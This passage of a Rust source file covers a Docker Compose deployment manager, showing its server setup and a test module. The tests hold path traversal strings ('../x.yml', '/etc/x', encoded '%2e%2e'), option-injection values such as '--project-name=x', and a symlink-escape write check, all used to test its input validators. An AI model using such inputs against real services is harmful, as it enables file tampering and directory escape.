    // Per-project state. A legacy single-tuple deployed.json migrates into
    // projects["work"].current via load_deployed_state.
    let mut restored = load_deployed_state(&work_dir);
    if restored.projects.is_empty() {
        // One-shot legacy migration (gated by a marker) for installs that predate
        // deployed.json. See migrate_legacy_deployed_version: this never backfills
        // a failed compose_up created under this code.
        if let Some(v) = migrate_legacy_deployed_version(&work_dir, &initial_actions) {
            restored = v;
        }
    }
    if !restored.projects.is_empty() {
        info!(projects = ?restored.projects.keys().collect::<Vec<_>>(), "Restored last-deployed per-project state");
    }
    // Mirror the most-recently-written project's `current` into the legacy
    // top-level fields so /version's top-level tuple is byte-identical to the
    // pre-#46 contract. BTreeMap iteration is name-ordered (not write-ordered);
    // a single-project CVM has exactly one entry, so the mirror is unambiguous
    // there — the case the byte-identity contract covers.
    let restored_top = restored
        .projects
        .values()
        .next_back()
        .map(|p| p.current.clone())
        .unwrap_or_default();

    // Resolve the image this process is running so the running version can be
    // attested — recorded as the `compose_manager_started` action below (hashed
    // into the attestation quote) and surfaced by /version.
    let running_image = current_image_digest().await;
    match &running_image {
        Some(img) => info!(image = %img, "Resolved running compose-manager image"),
        None => warn!("Could not resolve running compose-manager image digest (continuing)"),
    }

    let state = Arc::new(AppState {
        bearer_tokens,
        github_owner,
        github_repo_name,
        github_api_base: url::Url::parse(GITHUB_API_BASE).expect("static url"),
        github_raw_base: url::Url::parse(GITHUB_RAW_BASE).expect("static url"),
        default_branch: OnceCell::new(),
        min_tag_age_hours,
        work_dir,
        env_files,
        slack_webhook_url,
        instance_label,
        deployed_projects: StdRwLock::new(restored.projects),
        deployed_tag: StdRwLock::new(restored_top.tag),
        deployed_commit: StdRwLock::new(restored_top.commit),
        deployed_file: StdRwLock::new(restored_top.file),
        deployed_file_sha256: StdRwLock::new(restored_top.file_sha256),
        actions: RwLock::new(initial_actions),
        // Bounded timeouts: the compose lock is held across GitHub fetches in
        // compose_up/compose_down, so a hung GitHub call would otherwise gate
        // every subsequent docker op behind the OS TCP timeout.
        http: reqwest::Client::builder()
            .timeout(Duration::from_secs(30))
            .connect_timeout(Duration::from_secs(10))
            .build()
            .expect("reqwest client builder with valid timeouts"),
        compose_lock: Arc::new(Mutex::new(())),
        in_flight: Arc::new(StdMutex::new(None)),
        running_image: running_image.clone(),
    });

    // Record the running image into the action log so /v1/attestation/report
    // binds it into the TDX quote (report_data hashes the action list). Each
    // launcher swap / reboot restarts this process and appends a fresh entry,
    // so the latest compose_manager_started.image is the running digest.
    // Best-effort: a disk-persist failure still leaves the entry in memory for
    // this process, which is what attestation reads.
    let _ = record_action(&state, &DeploymentAction {
        timestamp: timestamp_now(),
        action: "compose_manager_started".into(),
        container: Some("compose-manager".into()),
        image: running_image,
        ..Default::default()
    })
    .await;

    let app = Router::new()
        .route("/compose/up", post(compose_up))
        .route("/compose/down", post(compose_down))
        .route("/compose/logs", post(compose_logs))
        .route("/docker/clean", post(docker_clean))
        .route("/docker/evict", post(docker_evict))
        .route("/docker/ps", get(docker_ps))
        .route("/docker/restart", post(docker_restart))
        .route("/host/gpu", get(host_gpu))
        .route("/host/cache", get(host_cache))
        .route("/status", get(status))
        .route("/dstack-agent/:action", post(dstack_agent_action))
        .route("/admin/kernel/algif-blacklist", post(algif_blacklist_action))
        .route("/admin/env", get(env_overrides::get_env).put(env_overrides::put_env))
        .route(
            "/admin/launcher/restart",
            get(launcher_restart::get_restart).post(launcher_restart::post_restart),
        )
        .route("/v1/attestation/report", get(attestation_report))
        .route("/version", get(version))
        .with_state(state);

    // TLS and plain HTTP share port 8080; see src/tls.rs. A missing or
    // unreadable certificate only disables TLS, never the server.
    let tls_source = tls::Source::from_env().unwrap_or_else(|e| {
        error!(error_kind = tls::error_kind(&e), "invalid TLS configuration; TLS is off");
        tls::Source::Off
    });
    let plain_http = tls::PlainHttp::from_env();
    if tls_source == tls::Source::Off && plain_http == tls::PlainHttp::Enforce {
        error!("plain HTTP policy is enforce and TLS is off: authenticated routes are refused; set TLS_PLAIN_HTTP=allow only for local development");
    } else if tls_source == tls::Source::Off {
        warn!("TLS is off and the plain HTTP policy is not enforce: authenticated requests are served over plain HTTP");
    }
    let acceptor = tls::start(tls_source.clone()).await;
    let listener = tokio::net::TcpListener::bind("0.0.0.0:8080").await?;
    info!(
        tls_source = %tls::describe(&tls_source),
        tls_loaded = acceptor.is_loaded(),
        "Server listening on port 8080 (TLS and plain HTTP)"
    );
    tls::serve(listener, app, acceptor, plain_http).await?;

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    // --- container inspect parsing ---

    #[test]
    fn inspect_null_fields_do_not_error_and_serving_container_is_reported() {
        let raw = r#"[
            {"Name": "/idle", "Args": null, "Config": {"Cmd": null, "Env": null}},
            {"Name": "/serving", "Args": ["--model", "org/model-a"], "Config": {"Cmd": null, "Env": ["A=b"]}}
        ]"#;
        let got = serving_containers_from_inspect(raw, "org/model-a").unwrap();
        assert_eq!(got, vec!["serving".to_string()]);
    }

    #[test]
    fn inspect_null_config_does_not_error() {
        let raw = r#"[{"Name": "/idle", "Args": null, "Config": null}]"#;
        assert!(serving_containers_from_inspect(raw, "org/model-a")
            .unwrap()
            .is_empty());
    }

    #[test]
    fn inspect_missing_fields_do_not_error() {
        assert!(serving_containers_from_inspect("[{}]", "org/model-a")
            .unwrap()
            .is_empty());
        let raw = r#"[{"Name": "/idle", "Config": {}}]"#;
        assert!(serving_containers_from_inspect(raw, "org/model-a")
            .unwrap()
            .is_empty());
    }

    #[test]
    fn inspect_invalid_json_fails_closed() {
        assert!(serving_containers_from_inspect("not json", "org/model-a").is_err());
        assert!(serving_containers_from_inspect("", "org/model-a").is_err());
        assert!(serving_containers_from_inspect(r#"{"Name": "/x"}"#, "org/model-a").is_err());
    }

    #[test]
    fn inspect_does_not_match_model_sharing_a_prefix() {
        let raw = r#"[
            {"Name": "/other", "Args": ["--model", "org/model-a-other"], "Config": {"Env": ["MODEL_NAME=org/model-a-other"]}}
        ]"#;
        assert!(serving_containers_from_inspect(raw, "org/model-a")
            .unwrap()
            .is_empty());
    }

    #[test]
    fn inspect_matches_model_from_cmd_and_env() {
        let raw = r#"[
            {"Name": "/by-cmd", "Args": null, "Config": {"Cmd": ["--model-path=org/model-a"], "Env": null}},
            {"Name": "/by-env", "Config": {"Env": ["MODEL_NAME=org/model-a"]}}
        ]"#;
        let got = serving_containers_from_inspect(raw, "org/model-a").unwrap();
        assert_eq!(got, vec!["by-cmd".to_string(), "by-env".to_string()]);
    }

    // --- request path / tag validation ---

    #[test]
    fn compose_file_validator_rejects_unsafe_names() {
        for bad in [
            "", ".", "..", "../x.yml", "a/../../b", "a/./b", "/etc/x", "%2e%2e/x", "a%2fb",
            "a\\b", "a?b", "a#b", "a:b", "a\0b", "a//b", "a/", "a b", "a\n", "caf\u{e9}.yml",
            &"a".repeat(300),
        ] {
            assert!(validate_compose_file(bad).is_err(), "should reject {:?}", bad);
        }
    }

    #[test]
    fn compose_file_validator_accepts_real_names() {
        for good in [
            "docker-compose.yml", "prod/GLM-5.3.yaml", "dir/sub/file.yml",
            "prod/GLM-5.3-Flash-SGL-TP2x4-W4AFP8-Q8Canary.yaml", "prod/Qwen3.5-122B.yaml",
            "scripts/fixtures/pre-v7/small-models.pre-v7.yaml", "a_b/c..d.yml",
        ] {
            assert!(validate_compose_file(good).is_ok(), "should accept {:?}", good);
        }
    }

    #[test]
    fn compose_file_validator_rejects_reserved_and_dot_leading_names() {
        for bad in [
            // compose-manager's and the launcher's own files
            "actions.json", "deployed.json", ".env.launcher", "env-overrides", "compose-manager.yml",
            "launcher-state.json", "launcher-restart-request.json",
            // their temp and lock siblings, and anything placed under those names
            "actions.json.tmp", "deployed.json.tmp", "compose-manager.yml.tmp", "launcher-state.json.lock",
            "launcher-state.json.lock/x.yaml", "actions.json/x.yaml", "env-overrides/prod.yaml",
            // ASCII case is ignored
            "Actions.JSON", "COMPOSE-MANAGER.YML",
            // a component starting with a dot, at any depth
            ".env", ".env.tmp.0011223344556677", ".hidden/x.yaml", ".github/workflows/ci.yaml",
            "prod/.env", "prod/.x.yaml.0000000000000001.tmp", "a/.b/c.yaml",
        ] {
            assert!(validate_compose_file(bad).is_err(), "should reject {:?}", bad);
            assert!(safe_target_path(Path::new("/app/work"), bad).is_err(), "should not map {:?}", bad);
            let (code, _) = validate_request_paths(None, Some(bad)).unwrap_err();
            assert_eq!(code, StatusCode::BAD_REQUEST, "{:?}", bad);
        }
    }

    #[test]
    fn compose_file_validator_accepts_names_close_to_reserved_ones() {
        for good in [
            // reserved names only count as the first component
            "prod/actions.json", "prod/deployed.json", "staging/compose-manager.yml",
            // a shared prefix is not a match
            "actions.jsonl", "deployed.json5", "env-overrides-test.yaml", "compose-manager.yaml",
            "launcher-state.yaml", "small-models.yaml", "experiments/a.b.yaml",
        ] {
            assert!(validate_compose_file(good).is_ok(), "should accept {:?}", good);
        }
    }

    #[test]
    fn tag_validator_rules() {
        for bad in ["", "..", "v1/../x", "/v1", "-v1", "a%2e%2e", "a b", "a?b", "a#b", "a\\b", "a//b", "v1/", "v1/./x", &"a".repeat(300)] {
            assert!(validate_tag_name(bad).is_err(), "should reject {:?}", bad);
        }
        for good in ["v0.0.13", "main", "release/v1.2", "0123456789abcdef0123456789abcdef01234567", "v1_rc-2"] {
            assert!(validate_tag_name(good).is_ok(), "should accept {:?}", good);
        }
    }

    fn raw_base() -> url::Url {
        url::Url::parse(GITHUB_RAW_BASE).unwrap()
    }

    #[test]
    fn raw_url_matches_expected_for_valid_input() {
        let u = raw_file_url(&raw_base(), "nearai", "cvm-compose-files", "v1.2.3", "prod/GLM-5.3.yaml").unwrap();
        assert_eq!(u.as_str(), "https://raw.githubusercontent.com/nearai/cvm-compose-files/v1.2.3/prod/GLM-5.3.yaml");
        let u = raw_file_url(&raw_base(), "o", "r", "release/v1", "a/b.yml").unwrap();
        assert_eq!(u.as_str(), "https://raw.githubusercontent.com/o/r/release/v1/a/b.yml");
    }

    #[test]
    fn raw_url_never_leaves_pinned_repo() {
        for (tag, file) in [
            ("v1", "../x.yml"), ("v1", "a/../../b"), ("v1", "%2e%2e/%2e%2e/x"),
            ("../other/repo", "a.yml"), ("v1/..", "a.yml"), ("v1", "/etc/x"), ("v1", "a?b=c"),
        ] {
            match raw_file_url(&raw_base(), "o", "r", tag, file) {
                Err(_) => {}
                Ok(u) => {
                    assert_eq!(u.host_str(), Some("raw.githubusercontent.com"));
                    assert!(u.path().starts_with("/o/r/"), "escaped: {}", u);
                    assert!(u.query().is_none() && u.fragment().is_none());
                    assert!(!u.path().split('/').any(|c| c == ".." || c == "."));
                }
            }
        }
    }

    #[test]
    fn push_raw_segments_cannot_change_owner_or_repo() {
        for (reference, file) in [
            ("v1", "../x.yml"), ("v1", "a/../../../b"), ("v1", "%2e%2e/%2e%2e/x"),
            ("../../evil/repo", "a.yml"), ("v1/%2e%2e", "a.yml"), ("v1", "a?b#c"), ("v1", "a\\..\\b"),
        ] {
            let u = push_raw_segments(&raw_base(), "o", "r", reference, file).unwrap();
            assert_eq!(u.host_str(), Some("raw.githubusercontent.com"), "{}", u);
            assert!(u.path().starts_with("/o/r/"), "escaped: {}", u);
            assert!(u.query().is_none() && u.fragment().is_none(), "{}", u);
            assert!(!u.path().split('/').any(|c| c == ".." || c == "."), "{}", u);
        }
    }

    #[test]
    fn fetch_status_is_400_for_a_missing_file_and_502_for_other_failures() {
        use reqwest::StatusCode as S;
        assert!(check_fetch_status(S::OK, "f", "t").is_ok());
        let (code, msg) = check_fetch_status(S::NOT_FOUND, "f.yml", "v1").unwrap_err();
        assert_eq!(code, StatusCode::BAD_REQUEST);
        assert!(msg.contains("not found at tag 'v1'"));
        // A 204 or 206 does not carry the whole file.
        for st in [
            S::NO_CONTENT, S::PARTIAL_CONTENT,
            S::FORBIDDEN, S::TOO_MANY_REQUESTS, S::INTERNAL_SERVER_ERROR, S::BAD_GATEWAY,
        ] {
            let (code, msg) = check_fetch_status(st, "f", "t").unwrap_err();
            assert_eq!(code, StatusCode::BAD_GATEWAY);
            assert!(msg.ends_with(&format!("HTTP {}", st.as_u16())), "{}", msg);
        }
    }

    #[tokio::test]
    async fn leaf_symlink_is_not_followed() {
        let base = std::env::temp_dir().join(format!("cm-leaf-{}", rand::random::<u64>()));
        let work = base.join("work");
        std::fs::create_dir_all(&work).unwrap();
        let victim = base.join("victim.txt");
        std::fs::write(&victim, "orig").unwrap();
        std::os::unix::fs::symlink(&victim, work.join("x.yaml")).unwrap();
        let r = write_target_file(&work, &work.join("x.yaml"), "pwn").await;
        assert!(r.is_err());
        assert_eq!(std::fs::read_to_string(&victim).unwrap(), "orig");
        // normal write works and replaces content atomically
        write_target_file(&work, &work.join("d/y.yaml"), "one").await.unwrap();
        write_target_file(&work, &work.join("d/y.yaml"), "two").await.unwrap();
        assert_eq!(std::fs::read_to_string(work.join("d/y.yaml")).unwrap(), "two");
        let leftovers: Vec<_> = std::fs::read_dir(work.join("d")).unwrap().collect();
        assert_eq!(leftovers.len(), 1);
        let _ = std::fs::remove_dir_all(&base);
    }

    #[tokio::test]
    async fn no_dirs_created_outside_work_dir_via_symlink() {
        let base = std::env::temp_dir().join(format!("cm-mk-{}", rand::random::<u64>()));
        let work = base.join("work");
        let outside = base.join("outside");
        std::fs::create_dir_all(&work).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::os::unix::fs::symlink(&outside, work.join("link")).unwrap();
        let r = prepare_target_dir(&work, &work.join("link/new/deeper/x.yaml")).await;
        assert!(r.is_err());
        assert!(!outside.join("new").exists());
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn service_name_validator() {
        for bad in ["-v", "--volumes", "--project-name=x", "", "a b", "_a", ".a", "a/b", "a\0", &"a".repeat(256)] {
            assert!(validate_service_name(bad).is_err(), "should reject {:?}", bad);
        }
        for good in ["vllm", "inference-proxy", "model_1.x", "0abc", &"a".repeat(255)] {
            assert!(validate_service_name(good).is_ok(), "should accept {:?}", good);
        }
        assert!(validate_service_names(&["ok".into(), "-v".into()]).is_err());
        assert!(validate_service_names(&[]).is_ok());
    }

    #[test]
    fn services_follow_double_dash_in_built_commands() {
        let wd = Path::new("/app/work");
        let svcs = vec!["vllm".to_string(), "proxy".to_string()];
        let cmd = build_compose_cmd(wd, "work", &["up", "-d"], "a.yaml", &[], &svcs, None, false);
        let args: Vec<_> = cmd.as_std().get_args().map(|a| a.to_str().unwrap().to_string()).collect();
        let tail: Vec<_> = args.iter().rev().take(3).rev().cloned().collect();
        assert_eq!(tail, ["--", "vllm", "proxy"]);
        let cmd = build_compose_cmd(wd, "work", &["down"], "a.yaml", &[], &[], None, false);
        assert!(!cmd.as_std().get_args().any(|a| a == "--"));
    }

    #[test]
    fn commit_sha_must_be_40_lowercase_hex() {
        assert!(ensure_commit_sha("0123456789abcdef0123456789abcdef01234567").is_ok());
        for bad in ["", "main", "../x", "0123456789ABCDEF0123456789ABCDEF01234567",
            "0123456789abcdef0123456789abcdef0123456", "0123456789abcdef0123456789abcdef012345678",
            "0123456789abcdef0123456789abcdef0123456g"] {
            assert!(ensure_commit_sha(bad).is_err(), "should reject {:?}", bad);
        }
    }

    #[tokio::test]
    async fn temp_file_removed_when_rename_fails() {
        let base = std::env::temp_dir().join(format!("cm-rn-{}", rand::random::<u64>()));
        let work = base.join("work");
        std::fs::create_dir_all(work.join("x.yaml")).unwrap(); // directory: rename over it fails
        let r = write_target_file(&work, &work.join("x.yaml"), "data").await;
        assert!(r.is_err());
        let names: Vec<_> = std::fs::read_dir(&work).unwrap().map(|e| e.unwrap().file_name()).collect();
        assert_eq!(names.len(), 1, "temp file left behind: {:?}", names);
        let _ = std::fs::remove_dir_all(&base);
    }

    async fn post_json(path: &str, body: &str) -> (StatusCode, String) {
        post_json_to(make_test_state(), path, body).await
    }

    async fn post_json_to(state: Arc<AppState>, path: &str, body: &str) -> (StatusCode, String) {
        use tower::ServiceExt;
        let app = Router::new()
            .route("/compose/up", post(compose_up))
            .route("/compose/down", post(compose_down))
            .route("/compose/logs", post(compose_logs))
            .route("/docker/restart", post(docker_restart))
            .with_state(state);
        let req = axum::http::Request::builder()
            .method("POST")
            .uri(path)
            .header("Authorization", "Bearer test-token")
            .header("Content-Type", "application/json")
            .body(Body::from(body.to_string()))
            .unwrap();
        let resp = tokio::time::timeout(std::time::Duration::from_secs(5), app.oneshot(req))
            .await
            .expect("handler must answer without an outside network call")
            .unwrap();
        let status = resp.status();
        let bytes = axum::body::to_bytes(resp.into_body(), 1 << 20).await.unwrap();
        (status, String::from_utf8_lossy(&bytes).into_owned())
    }

    #[tokio::test]
    async fn compose_handlers_reject_bad_inputs_with_400() {
        let cases = [
            ("/compose/up", r#"{"tag":"v1","file":"../x.yml"}"#),
            ("/compose/up", r#"{"tag":"../x","file":"a.yml"}"#),
            ("/compose/up", r#"{"tag":"v1","file":"a.yml","services":["-v"]}"#),
            ("/compose/up", r#"{"tag":"v1","file":"a.yml","materialize_only":true,"services":["--volumes"]}"#),
            ("/compose/down", r#"{"tag":"v1","file":"/etc/x"}"#),
            ("/compose/down", r#"{"tag":"-v1","file":"a.yml"}"#),
            ("/compose/down", r#"{"tag":"v1","file":"a.yml","services":["--project-name=x"]}"#),
            ("/compose/logs", r#"{"file":"a/../../b"}"#),
            ("/compose/logs", r#"{"file":"a.yml","services":["a b"]}"#),
            ("/docker/restart", r#"{"container":"--time=0"}"#),
            ("/compose/up", r#"{"tag":"v1","file":"deployed.json"}"#),
            ("/compose/up", r#"{"tag":"v1","file":".env.launcher","dry_run":true}"#),
            ("/compose/down", r#"{"tag":"v1","file":"compose-manager.yml"}"#),
            ("/compose/logs", r#"{"file":"prod/.env"}"#),
        ];
        for (path, body) in cases {
            let (status, msg) = post_json(path, body).await;
            assert_eq!(status, StatusCode::BAD_REQUEST, "{} {} -> {}", path, body, msg);
        }
    }

    #[test]
    fn target_path_stays_under_work_dir() {
        let wd = Path::new("/app/work");
        assert_eq!(safe_target_path(wd, "prod/x.yaml").unwrap(), Path::new("/app/work/prod/x.yaml"));
        assert!(safe_target_path(wd, "../x").is_err());
        assert!(safe_target_path(wd, "/etc/x").is_err());
        assert!(safe_target_path(wd, "a/../../x").is_err());
    }

    #[tokio::test]
    async fn symlinked_parent_escape_is_rejected() {
        let base = std::env::temp_dir().join(format!("cm-path-{}", rand::random::<u64>()));
        let work = base.join("work");
        let outside = base.join("outside");
        std::fs::create_dir_all(&work).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::os::unix::fs::symlink(&outside, work.join("link")).unwrap();
        assert!(prepare_target_dir(&work, &work.join("link/x.yaml")).await.is_err());
        assert!(prepare_target_dir(&work, &work.join("ok/x.yaml")).await.is_ok());
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn logs_project_defaults_to_work_and_preserves_explicit_scope() {
        let work_dir = Path::new("/app/work");
        for (json, expected) in [
            (r#"{}"#, "work"),
            (r#"{"project":"migration-preflight"}"#, "migration-preflight"),
        ] {
            let request: LogsRequest = serde_json::from_str(json).unwrap();
            let project = resolve_compose_project(request.project.as_deref(), work_dir).unwrap();
            assert_eq!(project, expected);
            assert_eq!(request.tail, default_tail());
            let cmd = docker_compose_command(work_dir, &["logs", "--tail", "15"],
                "prod/preflight.yaml", &["runtime.env".into()], &["preflight".into()], &project);
            let args: Vec<_> = cmd.get_args().map(|arg| arg.to_str().unwrap()).collect();
            assert_eq!(args, ["compose", "-p", expected, "-f", "prod/preflight.yaml",
                "--env-file", "runtime.env", "logs", "--tail", "15", "--", "preflight"]);
            assert_eq!(cmd.get_current_dir(), Some(work_dir));
        }
    }

    const STALE_ENDPOINT: &str = "Error response from daemon: endpoint with name web-1 already exists in network work_default";

    #[test]
    fn stale_endpoints_are_read_only_from_docker_error_lines() {
        let parse = |lines: &[&str]| parse_endpoint_errors(&lines.iter().map(|l| l.to_string()).collect());
        let pair = |network: &str, container: &str| (network.to_string(), container.to_string());

        assert_eq!(parse(&[
            " Container web-1  Starting",
            STALE_ENDPOINT,
            "Error response from daemon: failed to set up container networking: \
             endpoint with name db_1.x already exists in network backend ",
            STALE_ENDPOINT,
        ]), [pair("work_default", "web-1"), pair("backend", "db_1.x")]);

        for line in [
            "",
            "endpoint with name web-1 already exists in network work_default",
            "web-1: Error response from daemon: endpoint with name web-1 already exists in network work_default",
            "Error response from daemon: other text: endpoint with name web-1 already exists in network work_default",
            "Error response from daemon: endpoint with name web-1 already exists in network work_default and more",
            "Error response from daemon: endpoint with name  already exists in network work_default",
            "Error response from daemon: endpoint with name web-1 already exists in network ",
            "Error response from daemon: endpoint with name web 1 already exists in network work_default",
            "Error response from daemon: endpoint with name -web already exists in network work_default",
            "Error response from daemon: endpoint with name web-1 already exists in network --force",
            "Error response from daemon: endpoint with name web/1 already exists in network work_default",
            "Error response from daemon: endpoint with name web;1 already exists in network work_default",
            "Error response from daemon: endpoint with name web-1 already exists in network $work",
        ] {
            assert_eq!(parse(&[line]), [], "{}", line);
        }
    }

    /// The docker calls that clearing endpoint `web-1` of project `work` makes
    /// when the container lookup prints `lookup` and exits with `code`.
    async fn clear_endpoint_calls(lookup: &str, code: u8) -> Vec<String> {
        let dir = std::env::temp_dir().join(format!("cm-endpoint-{}", rand::random::<u64>()));
        std::fs::create_dir_all(&dir).unwrap();
        let docker = format!(
            "#!/bin/sh\nprintf '%s|' \"$@\" >> {log}\necho >> {log}\n\
             [ \"$1\" = container ] || exit 1\ncat {lookup}\nexit {code}\n",
            log = dir.join("log").display(), lookup = dir.join("lookup").display(), code = code,
        );
        std::fs::write(dir.join("lookup"), format!("{}\n", lookup)).unwrap();
        // Another process writes the script: a file this process had open for
        // writing can still be open in a child of a parallel test when it is
        // run ("Text file busy").
        let written = std::process::Command::new("sh")
            .args(["-c", "printf %s \"$1\" > \"$2\" && chmod 755 \"$2\"", "sh", docker.as_str()])
            .arg(dir.join("docker"))
            .status()
            .unwrap();
        assert!(written.success());

        let mut cmd = clear_endpoint_cmd("work", "work default", "web 1");
        cmd.env("PATH", format!("{}:/usr/bin:/bin", dir.display()));
        let out = cmd.output().await.unwrap();
        assert!(out.status.success(), "{}", lookup);
        assert!(out.stdout.is_empty() && out.stderr.is_empty(), "{}", lookup);
        let calls = std::fs::read_to_string(dir.join("log")).unwrap().lines().skip(1).map(String::from).collect();
        std::fs::remove_dir_all(&dir).unwrap();
        calls
    }

    #[tokio::test]
    async fn clearing_an_endpoint_only_touches_the_projects_own_container() {
        let remove = "rm|-f|--|web 1|";
        let disconnect = "network|disconnect|--force|--|work default|web 1|";
        // The container is in this project, or it is already gone.
        assert_eq!(clear_endpoint_calls("work", 0).await, [remove, disconnect]);
        assert_eq!(clear_endpoint_calls("Error response from daemon: No such container: web 1", 1).await, [disconnect]);
        // Another project, no project, or a lookup that fails for another reason.
        for (lookup, code) in [("other", 0), ("", 0), ("worker", 0), ("Cannot connect to the Docker daemon", 1), ("work", 1)] {
            assert_eq!(clear_endpoint_calls(lookup, code).await, [] as [&str; 0], "{}", lookup);
        }
    }

    /// A stream of shell `phases`, set up for the retry that a real `up` gets.
    fn stream_with_endpoint_retry(phases: &[&str]) -> NdjsonStream {
        let mut commands: VecDeque<AsyncCommand> = phases.iter().map(|phase| {
            let mut cmd = AsyncCommand::new("sh");
            cmd.args(["-c", phase]).stdout(std::process::Stdio::piped()).stderr(std::process::Stdio::piped());
            cmd
        }).collect();
        let mut child = commands.pop_front().unwrap().spawn().unwrap();
        NdjsonStream {
            stdout: child.stdout.take().map(|s| BufReader::new(s).lines()),
            stderr: child.stderr.take().map(|s| BufReader::new(s).lines()),
            wait_fut: Some(Box::pin(async move { child.wait().await })),
            pending_commands: commands,
            temp_env_file: None,
            done: false,
            compose_guard: None,
            completion: None,
            stderr_tail: VecDeque::new(),
            endpoint_retry: Some(EndpointRetry {
                work_dir: PathBuf::from("/app/work"),
                project: "work".into(),
                up_args: vec!["up".into(), "-d".into()],
                file: "web.yaml".into(),
                env_files: vec![],
                services: vec!["web".into()],
                temp_env_file: None,
            }),
            dry_run_lines: None,
            pending_terminal: None,
            staged: None,
            plan_files: None,
        }
    }

    #[tokio::test]
    async fn stale_endpoints_are_cleared_only_after_a_failed_up() {
        use futures::StreamExt;
        let report = format!("echo '{}' >&2;", STALE_ENDPOINT);
        for phases in [
            // an earlier phase fails and reports an endpoint
            vec![format!("{report} exit 1"), "exit 0".into()],
            // an earlier phase reports it, then `up` fails for another reason
            vec![format!("{report} exit 0"), "echo 'port is already allocated' >&2; exit 1".into()],
            // `up` reports it but succeeds
            vec!["exit 0".into(), format!("{report} exit 0")],
        ] {
            let phases: Vec<&str> = phases.iter().map(String::as_str).collect();
            let mut stream = stream_with_endpoint_retry(&phases);
            while stream.next().await.is_some() {}
            assert!(stream.endpoint_retry.is_some(), "recovered after {:?}", phases);
        }
    }

    #[tokio::test]
    async fn a_failed_up_clears_each_endpoint_then_retries_once() {
        let mut stream = stream_with_endpoint_retry(&["exit 0"]);
        stream.stderr_tail.extend([STALE_ENDPOINT.to_string(), STALE_ENDPOINT.to_string()]);
        let commands = stream.endpoint_recovery().unwrap();
        let args = |cmd: &AsyncCommand| -> Vec<String> {
            cmd.as_std().get_args().map(|a| a.to_str().unwrap().to_string()).collect()
        };
        assert_eq!(commands.len(), 2);
        assert_eq!(commands[0].as_std().get_program(), "sh");
        assert_eq!(args(&commands[0]), ["-c", CLEAR_ENDPOINT_SCRIPT, "sh", "work", "work_default", "web-1"]);
        assert_eq!(commands[1].as_std().get_program(), "docker");
        assert_eq!(args(&commands[1]), ["compose", "-p", "work", "-f", "web.yaml", "up", "-d", "--", "web"]);
        // The retry is used at most once.
        assert!(stream.endpoint_recovery().is_none());
    }

    #[test]
    fn logs_rejects_unsafe_explicit_projects() {
        for project in ["work", "dstack", "", "../work", "Mixed-Case", "--help"] {
            let request: LogsRequest = serde_json::from_value(serde_json::json!({"project": project})).unwrap();
            assert!(resolve_compose_project(request.project.as_deref(), Path::new("/app/work")).is_err());
        }
    }

    #[tokio::test]
    async fn logs_handler_checks_auth_and_rejects_invalid_project_without_docker() {
        let state = make_test_state();
        let unauthorized = compose_logs(State(state.clone()), HeaderMap::new(), None).await.into_response();
        assert_eq!(unauthorized.status(), StatusCode::UNAUTHORIZED);
        let mut headers = HeaderMap::new();
        headers.insert("authorization", "Bearer test-token".parse().unwrap());
        let request = LogsRequest { project: Some("dstack".into()), ..Default::default() };
        let invalid = compose_logs(State(state.clone()), headers, Some(Json(request))).await.into_response();
        assert_eq!(invalid.status(), StatusCode::BAD_REQUEST);
        assert!(state.actions.read().await.is_empty());
        assert!(state.deployed_projects.read().unwrap().is_empty());
    }

    #[tokio::test]
    #[ignore = "requires Docker; creates only two isolated synthetic log containers"]
    async fn logs_real_docker_isolates_default_and_explicit_projects() {
        let dir = temp_work_dir();
        let default_project = compose_project_name(&dir);
        let other_project = format!("{default_project}-other");
        struct Cleanup(PathBuf, Vec<String>);
        impl Drop for Cleanup {
            fn drop(&mut self) {
                for project in &self.1 {
                    let _ = run_docker_compose(&self.0, &["down"], "docker-compose.yml", &[], &[], project);
                }
                let _ = std::fs::remove_dir_all(&self.0);
            }
        }
        let _cleanup = Cleanup(dir.clone(), vec![default_project.clone(), other_project.clone()]);
        for (project, marker) in [(&default_project, "DEFAULT_ONLY"), (&other_project, "ISOLATED_ONLY")] {
            std::fs::write(dir.join("docker-compose.yml"), format!(
                "services:\n  probe:\n    image: ghcr.io/astral-sh/uv:python3.11-bookworm-slim@sha256:4f5d923c9dcea037f57bda425dd209f3ec643da2f0b74227f68d09dab0b3bb36\n    network_mode: none\n    read_only: true\n    cap_drop: [ALL]\n    command: [python3, -c, 'print(\"{marker}\")']\n"
            )).unwrap();
            run_docker_compose(&dir, &["up", "--abort-on-container-exit", "--exit-code-from", "probe"],
                "docker-compose.yml", &[], &["probe".into()], project).unwrap();
        }
        let mut state = make_test_state();
        Arc::get_mut(&mut state).unwrap().work_dir = dir;
        for (project, wanted, forbidden) in [
            (None, "DEFAULT_ONLY", "ISOLATED_ONLY"),
            (Some(other_project), "ISOLATED_ONLY", "DEFAULT_ONLY"),
        ] {
            let mut headers = HeaderMap::new();
            headers.insert("authorization", "Bearer test-token".parse().unwrap());
            let request = LogsRequest { file: None, project, tail: 15, services: vec!["probe".into()] };
            let response = compose_logs(State(state.clone()), headers, Some(Json(request))).await.into_response();
            assert_eq!(response.status(), StatusCode::OK);
            let body = axum::body::to_bytes(response.into_body(), 65536).await.unwrap();
            let json: serde_json::Value = serde_json::from_slice(&body).unwrap();
            let output = json["output"].as_str().unwrap();
            assert!(output.contains(wanted), "Selected project output missing");
            assert!(!output.contains(forbidden), "Other project output leaked");
        }
        assert!(state.actions.read().await.is_empty());
        assert!(state.deployed_projects.read().unwrap().is_empty());
    }

    #[test]
    fn deployed_version_from_actions_picks_latest_compose_up() {
        let mut up1 = DeploymentAction::default();
        up1.action = "compose_up".into();
        up1.tag = Some("v1".into());
        up1.file = Some("a.yaml".into());
        let mut up2 = DeploymentAction::default();
        up2.action = "compose_up".into();
        up2.tag = Some("v2".into());
        up2.file = Some("b.yaml".into());
        let mut down = DeploymentAction::default();
        down.action = "compose_down".into();

        // Latest compose_up wins; a later compose_down doesn't blank it.
        let v = deployed_version_from_actions(&[up1, up2, down]).unwrap();
        assert_eq!(v.tag.as_deref(), Some("v2"));
        assert_eq!(v.file.as_deref(), Some("b.yaml"));

        // No compose_up -> no migration source.
        let mut started = DeploymentAction::default();
        started.action = "compose_manager_started".into();
        assert!(deployed_version_from_actions(&[started]).is_none());
        assert!(deployed_version_from_actions(&[]).is_none());
    }

    fn compose_up_action(tag: &str, file: &str) -> DeploymentAction {
